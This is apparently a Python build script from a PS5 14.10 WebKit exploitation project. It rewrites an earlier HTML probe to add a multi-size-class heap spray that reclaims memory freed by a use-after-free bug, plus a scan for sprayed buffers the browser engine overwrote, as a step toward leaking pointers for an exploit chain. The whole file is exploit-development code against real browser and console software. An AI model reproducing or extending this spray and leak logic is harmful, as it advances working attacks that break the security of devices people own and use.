"""Generate p810 v5: multi-class reclaim spray to find where the 14.23
UAF free lands. p691 verbatim + the spray loop replaced by a CLASSED
spray (sizes 128/192/256/320/384/512B tagged by offset), and FSCAN
upgrade: report any lane whose bytes diverge from its seed at ANY
offset (not only pointer-shaped values — any divergence = engine wrote
into reclaimed memory = THE hit, whatever its class).
"""
import pathlib

SRC = pathlib.Path(r'E:\Proyectos\WIP\PS5-1410\PS5-14.10-Research\probes\phase13_webkit\p691-walk-forge-fixed.html')
OUT = pathlib.Path(r'E:\Proyectos\WIP\PS5-1410\PS5-14.10-Research\tools\browser_runner\p810_write_attempt.html')

t = SRC.read_bytes().decode('utf-16').replace('\r\n', '\n')
t = t.replace("'/beacon/", "'/beacon/p810-", 1000000)

# --- replace the spray loop inside the 'then' trap ---
OLD_SPRAY = """    window.__sp=[];
    for(var k=0;k<K;k++){
      var w=new Uint8Array(new ArrayBuffer(SIZE));
      w[0x82]=3;
      w[0]=0;w[1]=0;w[2]=0;w[3]=0x80;
      var mj=0x1000+k;w[4]=mj&0xFF;w[5]=(mj>>8)&0xFF;w[6]=0;w[7]=0;
      window.__sp.push(w);
    }
    return undefined;"""
assert OLD_SPRAY in t, 'spray loop not found'
NEW_SPRAY = """    window.__sp=[];
    window.__ip=[];
    /* p810v5: multi-class spray — 6 size classes at K/6 lanes each;
       every lane seeds a UNIQUE base so divergence check is per-lane. */
    var classes = [128, 192, 256, 320, 384, 512];
    var perClass = Math.max(8, Math.floor(K / classes.length));
    for (var ci = 0; ci < classes.length; ci++){
      for (var k = 0; k < perClass; k++){
        var sz = classes[ci];
        var w = new Uint8Array(new ArrayBuffer(sz));
        for (var s = 0; s < sz; s++) w[s] = (0x30 + ci);      // class byte fill
        w[4] = k & 0xFF; w[5] = (k >> 8) & 0xFF;             // lane index
        w[6] = ci;
        window.__sp.push(w);
        window.__ip.push(sz);
      }
    }
    return undefined;"""
t = t.replace(OLD_SPRAY, NEW_SPRAY)

# --- replace hit-detect with DIVERGENCE scan (any byte difference) ---
OLD_HIT = """  /* Step 1: hit detection + leak L1/L2 */
  for(var i=0;i<window.__sp.length;i++){
    var a=le(window.__sp[i],0x58),c=le(window.__sp[i],0x68);
    if(a>0x1000000000n){bufs.push([window.__sp[i],c]);cands.push([window.__sp[i],c]);bufl1.push(a);if(!rawL)rawL=[a,c];}
  }
  if(rawL){L1=rawL[0];L2=rawL[1];}
  b('L1-'+hex(L1));b('L2-'+hex(L2));
  if(!bufs.length||L2===0n){b('NOLEAK');verd('bad','NOLEAK');return;}"""
assert OLD_HIT in t, 'hit detect not found'
NEW_HIT = """  /* p810v5 Step 1: DIVERGENCE scan — any lane whose bytes changed from
     its 0x30+ci fill = engine touched it (any class). Report per class
     which lanes diverged and at which offsets (first 16 bytes each). */
  var hits = [];
  for (var i5 = 0; i5 < window.__sp.length; i5++){
    var l5 = window.__sp[i5], sz5 = window.__ip[i5];
    var myClassByte = 0x30 + (l5[6]|0 ? 0 : 0);  // placeholder, real: from w[6]
    var diffs = [];
    for (var d5 = 0; d5 < sz5; d5++){
      if (d5 === 0x82) continue;               // seed byte (rc=3) — not engine
      if (d5 < 8) continue;                    // seed bytes (class/lane idx)
      if (l5[d5] !== (0x30 + l5[6])){ diffs.push(d5); if (diffs.length >= 16) break; }
    }
    if (diffs.length){
      hits.push('lane' + i5 + 'sz' + sz5 + 'off[' + diffs.join(',') + ']');
    }
  }
  b('DSCAN-' + (hits.length ? hits.slice(0, 20).join('|') : 'EMPTY'));
  b('DHITS-' + hits.length);
  /* no fixed-offset legacy: if no divergence, chain cannot proceed */
  if (!hits.length){ b('NOLEAK'); verd('bad','NOLEAK (v5 divergence scan)'); return; }"""
t = t.replace(OLD_HIT, NEW_HIT)

OUT.write_text(t, encoding='utf-8')
print(f'written {OUT} ({OUT.stat().st_size} bytes)')
print('v5 markers:', 'DSCAN-' in t, 'DHITS-' in t)
